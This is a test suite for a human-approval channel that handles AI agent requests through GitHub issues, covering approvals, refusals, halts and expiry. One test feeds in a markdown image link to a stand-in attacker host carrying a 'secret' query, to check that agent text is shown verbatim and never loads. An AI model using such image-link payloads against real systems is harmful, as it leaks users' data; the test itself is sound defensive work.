import { afterEach, beforeEach, expect, test } from "bun:test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { Scanner } from "../changes/scan";
import { EventLog } from "../event-log/event-log";
import { HaltState, liftHalt } from "../halt/halt";
import { isRecord } from "../util/guards";
import { ACTION_MARKER, channelState, requestApproval, syncChannel, verbatim, type RequestContext } from "./channel";
import { FakeIssues } from "./fake-issues";
import type { ApprovalRequest } from "./requests";

let root: string;
let log: EventLog;
let issues: FakeIssues;
const approvers = new Set(["@approver", "@second"]);
const NOW = new Date("2026-12-01T12:00:00Z");
const task = { taskId: "t-1", laneId: "lane-0001", repo: "tsontario/straight-facts" };
/** Finds nothing, except text with this marker in it. */
const FLAGGED = "flag-me";
const scanner: Scanner = { commits: async () => true, text: async text => !text.includes(FLAGGED) };

beforeEach(() => {
	root = mkdtempSync(join(tmpdir(), "sf-approvals-test-"));
	log = EventLog.open(join(root, "events.sqlite"));
	issues = new FakeIssues();
});

afterEach(() => {
	log.close();
	rmSync(root, { recursive: true, force: true });
});

const raise: ApprovalRequest = {
	decision: "Raise the task's budget by $2 so the test suite can finish.",
	options: ["Raise it", "Stop the task"],
	recommendation: "Raise it: the suite is 90% done.",
	evidence: "The proxy refused the last call: the task budget cannot cover it.",
	action: { kind: "budget_raise", moneyUsd: 2, tokens: 100_000 },
};
const context = (): RequestContext => ({ log, approvers, issues, scanner, task });
const rethrow = (_: number, error: unknown): never => {
	throw error;
};
const sync = () => syncChannel({ log, approvers, issues, halt: { log, approvers, haltDir: join(root, "halt") }, now: () => NOW, onError: rethrow });
const events = (type: string): unknown[] => [...log.read()].filter(event => event.type === type).map(event => ({ actor: event.actor, ...(isRecord(event.payload) ? event.payload : {}) }));

test("opens a private issue for a request, and records the action, never the agent's text", async () => {
	const outcome = await requestApproval(context(), raise);
	expect(outcome).toMatchObject({ ok: true, issue: 1, cites: [] });
	const opened = issues.issues.get(1);
	expect(opened?.title).toBe("Approval needed: raise the task's budget by $2 and 100000 tokens (task t-1)");
	expect(opened?.body).toContain("```text\nThe proxy refused the last call: the task budget cannot cover it.\n```");
	expect(opened?.body).toContain(`\`${ACTION_MARKER} ${outcome.ok ? outcome.request : ""} {"kind":"budget_raise","money_usd":2,"tokens":100000}\``);
	const requested = [...log.read()].filter(event => event.type === "approval.requested");
	expect(requested.map(event => [event.actor, event.task, event.payload])).toEqual([
		["control-plane", "t-1", { request: outcome.ok ? outcome.request : "", issue: 1, action: { kind: "budget_raise", money_usd: 2, tokens: 100_000 }, cites: [] }],
	]);
	expect(JSON.stringify([...log.read()])).not.toContain("90% done");
});

test("shows the agent's text as written, so an image or a link in it never renders or loads", async () => {
	const evidence = "see ![x](https://attacker.example/?d=secret) and ```` a fence ```` and <img src=x>";
	await requestApproval(context(), { ...raise, evidence });
	expect(issues.issues.get(1)?.body).toContain(`\`\`\`\`\`text\n${evidence}\n\`\`\`\`\``);
	expect(verbatim("plain")).toBe("```text\nplain\n```");
});

test("records an approval only from a person on the roster, once, until the date they give", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@someone", "/approve until 2026-12-15");
	issues.add(1, "@approver", "/approve until 2026-12-15", false);
	issues.add(1, "@approver", "Looks fine, but let me think.");
	issues.add(1, "@approver", "/approve until 2027-12-31");
	const approval = issues.add(1, "@Approver", "/approve until 2026-12-15");
	issues.add(1, "@second", "/approve until 2026-12-20");
	await sync();
	await sync();
	expect(events("approval.granted")).toEqual([{ actor: "@approver", request: expect.any(String), comment: approval.id, until: "2026-12-15" }]);
	expect(issues.replies(1)).toEqual(["Approved by @approver until 2026-12-15. The control plane carries it out while the task's session runs."]);
});

test("a refusal binds: a later request for the same thing cites it, and only the refuser can approve it", async () => {
	await requestApproval(context(), raise);
	const refusal = issues.add(1, "@approver", "/refuse");
	await sync();
	expect(events("approval.refused")).toEqual([{ actor: "@approver", request: expect.any(String), comment: refusal.id }]);

	// A new request for a budget raise for the same task cites the refusal.
	const again = await requestApproval(context(), { ...raise, action: { kind: "budget_raise", moneyUsd: 1, tokens: 0 } });
	expect(again).toMatchObject({ ok: true, issue: 2, cites: [1] });
	expect(issues.issues.get(2)?.body).toContain("**Refused before:** #1.");
	// Another approver can't override it; the approver who refused can, which withdraws it.
	issues.add(2, "@second", "/approve until 2026-12-15");
	await sync();
	expect(events("approval.granted")).toEqual([]);
	await sync();
	expect(issues.replies(2)).toEqual(["Not approved: @approver's refusal on #1 still stands. Only they can withdraw it."]);
	issues.add(2, "@approver", "/approve until 2026-12-15");
	await sync();
	expect(events("approval.withdrawn").map(event => (isRecord(event) ? event.request : undefined))).toEqual([again.ok ? channelState(log, approvers).byIssue.get(1)?.request : ""]);
	expect(events("approval.granted")).toHaveLength(1);
	// A different kind of action, or another task, is a different request.
	expect(await requestApproval(context(), { ...raise, action: { kind: "network_widen", hosts: ["example.com"], methods: ["GET"], readOnly: [] } })).toMatchObject({ cites: [] });
});

test("a refusal binds requests opened before it too", async () => {
	await requestApproval(context(), raise);
	await requestApproval(context(), { ...raise, action: { kind: "budget_raise", moneyUsd: 1, tokens: 0 } });
	issues.add(2, "@approver", "/refuse");
	issues.add(1, "@second", "/approve until 2026-12-15");
	await sync();
	expect(events("approval.granted")).toEqual([]);
	expect(issues.replies(1)).toEqual(["Not approved: @approver's refusal on #2 still stands. Only they can withdraw it."]);
	issues.add(1, "@approver", "/approve until 2026-12-15");
	issues.add(2, "@approver", "/approve until 2026-12-15");
	await sync();
	expect([events("approval.withdrawn").length, events("approval.granted").length]).toEqual([1, 1]);
});

test("reads new comments in one call each pass; one issue's trouble stops nothing else, and holds nothing back", async () => {
	const asked: number[] = [];
	class Broken extends FakeIssues {
		override async commentsSince(since: Date) {
			asked.push(since.getTime());
			return super.commentsSince(since);
		}
		override async reply(issue: number, body: string) {
			if (issue === 1) throw new Error("GitHub is having trouble with #1");
			return super.reply(issue, body);
		}
	}
	issues = new Broken();
	const failed: number[] = [];
	const cursor: { since?: Date } = {};
	const pass = () => syncChannel({ log, approvers, issues, halt: { log, approvers, haltDir: join(root, "halt") }, now: () => NOW, cursor, onError: issue => failed.push(issue) });
	// A request whose issue can't take the factory's reply, and a halt.
	await requestApproval(context(), raise);
	issues.add(1, "@approver", "/approve until 2026-12-15", true, new Date(Date.now() - 3_600_000));
	log.append({ type: "halt.raised", actor: "@approver", payload: { scope: "factory", reason: "test" } });
	await pass();
	// The approval was recorded before its reply failed, so the cursor moves on.
	expect(events("approval.granted")).toHaveLength(1);
	expect(failed).toEqual([1]);
	const mark = cursor.since?.getTime() ?? 0;
	expect(mark).toBeGreaterThan(Date.now() - 60_000);
	// The first pass read back further than any approval lasts; the next reads from the
	// cursor, less five minutes for clock skew, in one call.
	expect(asked[0]).toBeLessThan(Date.now() - 399 * 86_400_000);
	issues.add(2, "@approver", "/lift");
	const before = issues.reads;
	await pass();
	expect([issues.reads - before, asked.at(-1)]).toEqual([1, mark - 5 * 60_000]);
	expect(new HaltState(log, approvers).refresh().scopes).toEqual([]);
});

test("holds its cursor at a reply it couldn't record, records an issue GitHub lost as closed, and reads on where a listing stopped", async () => {
	const failed: number[] = [];
	const cursor: { since?: Date } = {};
	const pass = () => syncChannel({ log, approvers, issues, halt: { log, approvers, haltDir: join(root, "halt") }, now: () => NOW, cursor, onError: issue => failed.push(issue) });
	await requestApproval(context(), raise);
	const approval = issues.add(1, "@approver", "/approve until 2026-12-15", true, new Date(Date.now() - 3_600_000));
	// The log refuses the approval once, as SQLite does when another writer holds it.
	const append = log.append.bind(log);
	let busy = true;
	log.append = event => {
		if (event.type === "approval.granted" && busy) {
			busy = false;
			throw new Error("database is locked");
		}
		return append(event);
	};
	await pass();
	expect([failed, events("approval.granted"), cursor.since]).toEqual([[1], [], approval.updated]);
	await pass();
	expect(events("approval.granted")).toHaveLength(1);
	expect(cursor.since?.getTime()).toBeGreaterThan(approval.updated.getTime());

	// Carried out, then the issue was deleted: recorded closed once, not retried.
	const request = channelState(log, approvers).byIssue.get(1)?.request ?? "";
	log.append({ type: "reserved.taken", actor: "control-plane", task: "t-1", lane: "lane-0001", payload: { request } });
	issues.gone.add(1);
	await pass();
	await pass();
	expect(failed).toEqual([1]);
	expect(events("approvals.closed")).toEqual([{ actor: "control-plane", issue: 1, gone: true }]);

	// A listing that stops short is read on from its last comment, at the next pass.
	await requestApproval(context(), { ...raise, action: { kind: "network_widen", hosts: ["example.com"], methods: [], readOnly: [] } });
	issues.pageLimit = 2;
	delete cursor.since;
	issues.add(2, "@someone", "first", true, new Date(Date.now() - 3 * 3_600_000));
	const second = issues.add(2, "@someone", "second", true, new Date(Date.now() - 2 * 3_600_000));
	issues.add(2, "@approver", "/approve until 2026-12-15", true, new Date(Date.now() - 3_600_000));
	await pass();
	expect(events("approval.granted")).toHaveLength(1);
	const reached = (): Date | undefined => cursor.since;
	expect(reached()).toEqual(second.updated);
	await pass();
	expect(events("approval.granted")).toHaveLength(2);
});

test("withdraws a refusal on its own issue, and closes it", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@approver", "/refuse");
	await sync();
	issues.add(1, "@second", "/withdraw");
	await sync();
	expect(events("approval.withdrawn")).toEqual([]);
	issues.add(1, "@approver", "/withdraw");
	await sync();
	expect(events("approval.withdrawn")).toHaveLength(1);
	expect(issues.issues.get(1)?.closed).toBe(true);
	expect(await requestApproval(context(), raise)).toMatchObject({ ok: true, cites: [] });
});

test("lets an unused approval lapse at its date, and closes a request once it is carried out", async () => {
	await requestApproval(context(), raise);
	await requestApproval(context(), { ...raise, action: { kind: "network_widen", hosts: ["example.com"], methods: [], readOnly: [] } });
	issues.add(1, "@approver", "/approve until 2026-12-01");
	issues.add(2, "@approver", "/approve until 2026-12-15");
	await sync();
	const late = () => syncChannel({ log, approvers, issues, halt: { log, approvers, haltDir: join(root, "halt") }, now: () => new Date("2026-12-02T00:00:01Z"), onError: rethrow });
	await late();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: channelState(log, approvers).byIssue.get(1)?.request, code: "expired" }]);
	const second = channelState(log, approvers).byIssue.get(2);
	log.append({ type: "reserved.taken", actor: "control-plane", task: "t-1", lane: "lane-0001", payload: { request: second?.request ?? "" } });
	// Only a request's first outcome counts.
	log.append({ type: "reserved.failed", actor: "control-plane", task: "t-1", lane: "lane-0001", payload: { request: second?.request ?? "", code: "failed" } });
	await late();
	expect([issues.issues.get(1)?.closed, issues.issues.get(2)?.closed]).toEqual([true, true]);
	expect(issues.replies(2).at(-1)).toBe("Carried out.");
});

test("refuses a request while a halt covers the task, past five open ones, or with a mention or a finding", async () => {
	for (let count = 0; count < 5; count += 1) expect(await requestApproval(context(), raise)).toMatchObject({ ok: true });
	expect(await requestApproval(context(), raise)).toMatchObject({ ok: false, code: "too_many" });
	const other = { ...task, taskId: "t-2" };
	const ask = (request: ApprovalRequest) => requestApproval({ ...context(), task: other }, request);
	expect(await ask({ ...raise, evidence: "Ask @someone about it" })).toMatchObject({ ok: false, code: "references" });
	expect(await ask({ ...raise, evidence: `the token is ${FLAGGED}` })).toMatchObject({ ok: false, code: "secret" });
	log.append({ type: "halt.raised", actor: "@approver", payload: { scope: "lane:lane-0001", reason: "test" } });
	expect(await ask(raise)).toMatchObject({ ok: false, code: "halted" });
	expect(issues.issues.size).toBe(5);
	expect(events("approval.request_refused").map(event => (isRecord(event) ? event.code : undefined))).toEqual(["too_many", "references", "secret", "halted"]);
});

test("reports a halt in its own issue once, and lifts it on an approver's /lift", async () => {
	const halt = { log, approvers, haltDir: join(root, "halt") };
	log.append({ type: "halt.raised", actor: "@approver", payload: { scope: "repo:tsontario/straight-facts", reason: "something looks wrong" } });
	await sync();
	await sync();
	expect([...issues.issues.values()].map(issue => issue.title)).toEqual(["Halt in force: repo:tsontario/straight-facts"]);
	issues.add(1, "@someone", "/lift");
	issues.add(1, "@approver", "/lift", false);
	await sync();
	expect(new HaltState(log, approvers).refresh().scopes).toEqual(["repo:tsontario/straight-facts"]);
	const lift = issues.add(1, "@approver", "/lift");
	await sync();
	expect(new HaltState(log, approvers).refresh().scopes).toEqual([]);
	expect(events("halt.lifted")).toEqual([{ actor: "@approver", scope: "repo:tsontario/straight-facts", comment: lift.id }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
	// A halt lifted another way closes its issue too.
	log.append({ type: "halt.raised", actor: "@approver", payload: { scope: "factory", reason: "" } });
	await sync();
	await liftHalt(halt, "factory", "@approver");
	await sync();
	expect(issues.issues.get(2)?.closed).toBe(true);
});

test("delivers each pending interruption once", async () => {
	const payload = { category: "image_flagged", decision: "Rebuild the sandbox image?", options: ["Rebuild", "Wait"], recommendation: "Rebuild", evidence: { flag: "critical" } };
	log.append({ type: "interruption.pending", actor: "control-plane", payload });
	log.append({ type: "interruption.pending", actor: "someone", payload });
	await sync();
	await sync();
	expect([...issues.issues.values()].map(issue => issue.title)).toEqual(["image flagged: Rebuild the sandbox image?"]);
	expect(issues.issues.get(1)?.body).toContain('"flag": "critical"');
	expect(events("interruption.delivered")).toEqual([{ actor: "control-plane", interruption: 1, issue: 1 }]);
});

const stopSession = (taskId = "t-1"): void => {
	log.append({ type: "sandbox.stopped", actor: "control-plane", task: taskId, lane: "lane-0001", payload: { reason: "exited", exit_code: 0, wall_ms: 1 } });
};
const requestId = (issue: number): string => channelState(log, approvers).byIssue.get(issue)?.request ?? "";

test("closes an unanswered request whose task's session ended, recording why first", async () => {
	await requestApproval(context(), raise);
	stopSession();
	await sync();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "session_ended" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
	expect(issues.replies(1).at(-1)).toContain("session ended");
	expect(issues.replies(1).at(-1)).toContain("nothing will be carried out");
	const types = [...log.read()].map(event => event.type);
	expect(types.indexOf("reserved.failed")).toBeLessThan(types.indexOf("approvals.closed"));
	await sync();
	expect(events("reserved.failed")).toHaveLength(1);
	expect(issues.replies(1)).toHaveLength(1);
});

test("closes an approved request its session never carried out, even before the approval expires", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@approver", "/approve until 2026-12-15");
	await sync();
	expect(issues.issues.get(1)?.closed).toBe(false);
	stopSession();
	await sync();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "session_ended" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
	expect(issues.replies(1).at(-1)).toContain("session ended");
});

test("keeps a refused request open after its session ends, so the refusal can still be withdrawn", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@approver", "/refuse");
	await sync();
	stopSession();
	await sync();
	await sync();
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
	issues.add(1, "@approver", "/withdraw");
	await sync();
	expect(events("approval.withdrawn")).toHaveLength(1);
	expect(issues.issues.get(1)?.closed).toBe(true);
});

test("leaves alone a request whose task's session has not ended since it was made", async () => {
	stopSession();
	await requestApproval(context(), raise);
	await requestApproval({ ...context(), task: { ...task, taskId: "t-2" } }, { ...raise, action: { kind: "network_widen", hosts: ["example.com"], methods: [], readOnly: [] } });
	stopSession("t-3");
	await sync();
	expect(events("reserved.failed")).toEqual([]);
	expect([issues.issues.get(1)?.closed, issues.issues.get(2)?.closed]).toEqual([false, false]);
});

test("records a refusal written before the session stopped, and keeps the request open", async () => {
	await requestApproval(context(), raise);
	const refusal = issues.add(1, "@approver", "/refuse");
	stopSession();
	await sync();
	expect(events("approval.refused")).toEqual([{ actor: "@approver", request: requestId(1), comment: refusal.id }]);
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
});

test("records an approval written before the session stopped, then closes the request as session_ended", async () => {
	await requestApproval(context(), raise);
	const approval = issues.add(1, "@approver", "/approve until 2026-12-15");
	stopSession();
	await sync();
	expect(events("approval.granted")).toEqual([{ actor: "@approver", request: requestId(1), comment: approval.id, until: "2026-12-15" }]);
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "session_ended" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
});

/** A pass that reports each issue's trouble, so a test can make one fail without the pass throwing. */
const syncQuietly = (errors: unknown[] = [], at: Date = NOW) =>
	syncChannel({ log, approvers, issues, halt: { log, approvers, haltDir: join(root, "halt") }, now: () => at, onError: (_, error) => errors.push(error) });

test("closes nothing as session_ended on a pass whose listing stopped short, and closes it at the next complete one", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@someone", "first");
	issues.add(1, "@someone", "second");
	stopSession();
	issues.pageLimit = 1;
	await sync();
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
	expect(issues.replies(1)).toEqual([]);
	issues.pageLimit = Number.POSITIVE_INFINITY;
	await sync();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "session_ended" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
});

test("closes nothing as session_ended on a pass whose listing failed, and closes it at the next one", async () => {
	await requestApproval(context(), raise);
	stopSession();
	const list = issues.commentsSince.bind(issues);
	let broken = true;
	issues.commentsSince = async since => {
		if (broken) throw new Error("GitHub is unavailable");
		return list(since);
	};
	const errors: unknown[] = [];
	await syncQuietly(errors);
	expect(errors).toHaveLength(1);
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
	broken = false;
	await syncQuietly(errors);
	expect(errors).toHaveLength(1);
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "session_ended" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
});

test("doesn't close a request as session_ended in a pass that couldn't record a reply on it, and records the refusal at the next", async () => {
	await requestApproval(context(), raise);
	const refusal = issues.add(1, "@approver", "/refuse");
	stopSession();
	// The log refuses the refusal once, as SQLite does when another writer holds it.
	const append = log.append.bind(log);
	let busy = true;
	log.append = event => {
		if (event.type === "approval.refused" && busy) {
			busy = false;
			throw new Error("database is locked");
		}
		return append(event);
	};
	const errors: unknown[] = [];
	await syncQuietly(errors);
	expect(errors).toHaveLength(1);
	expect(events("approval.refused")).toEqual([]);
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
	await syncQuietly(errors);
	expect(errors).toHaveLength(1);
	expect(events("approval.refused")).toEqual([{ actor: "@approver", request: requestId(1), comment: refusal.id }]);
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
});

test("doesn't take a sandbox.stopped that the control plane didn't write for the end of a session", async () => {
	await requestApproval(context(), raise);
	for (const actor of ["someone", "@approver"]) log.append({ type: "sandbox.stopped", actor, task: "t-1", lane: "lane-0001", payload: { reason: "exited", exit_code: 0, wall_ms: 1 } });
	await sync();
	await sync();
	expect(channelState(log, approvers).byIssue.get(1)?.sessionEnded).toBe(false);
	expect(events("reserved.failed")).toEqual([]);
	expect(issues.issues.get(1)?.closed).toBe(false);
});

const EXPIRED_TEXT = "the approval expired";
const late = () => syncQuietly([], new Date("2026-12-02T00:00:01Z"));

test("gives a request whose approval already expired one reserved.failed when its session ends later, not a second", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@approver", "/approve until 2026-12-01");
	await sync();
	await late();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "expired" }]);
	stopSession();
	await late();
	await late();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "expired" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
	// The approval's own reply, then one closing reply.
	expect(issues.replies(1)).toHaveLength(2);
	expect(issues.replies(1).at(-1)).toContain(EXPIRED_TEXT);
});

test("gives a request whose approval expires in the pass that sees its session end one reserved.failed", async () => {
	await requestApproval(context(), raise);
	issues.add(1, "@approver", "/approve until 2026-12-01");
	await sync();
	stopSession();
	await late();
	await late();
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "expired" }]);
	expect(issues.issues.get(1)?.closed).toBe(true);
	// The approval's own reply, then one closing reply.
	expect(issues.replies(1)).toHaveLength(2);
	expect(issues.replies(1).at(-1)).toContain(EXPIRED_TEXT);
});

test("retries a session_ended close whose reply failed, with the same text, and records no second reserved.failed", async () => {
	await requestApproval(context(), raise);
	stopSession();
	const reply = issues.reply.bind(issues);
	let busy = true;
	issues.reply = async (issue, body) => {
		if (busy) {
			busy = false;
			throw new Error("GitHub is unavailable");
		}
		return reply(issue, body);
	};
	const errors: unknown[] = [];
	await syncQuietly(errors);
	expect(errors).toHaveLength(1);
	expect(events("reserved.failed")).toEqual([{ actor: "control-plane", request: requestId(1), code: "session_ended" }]);
	expect(issues.issues.get(1)?.closed).toBe(false);
	expect(issues.replies(1)).toEqual([]);
	await syncQuietly(errors);
	await syncQuietly(errors);
	expect(errors).toHaveLength(1);
	expect(events("reserved.failed")).toHaveLength(1);
	expect(issues.issues.get(1)?.closed).toBe(true);
	expect(issues.replies(1)).toHaveLength(1);
	expect(issues.replies(1).at(-1)).toContain("the task's session ended, so nothing will be carried out");
});
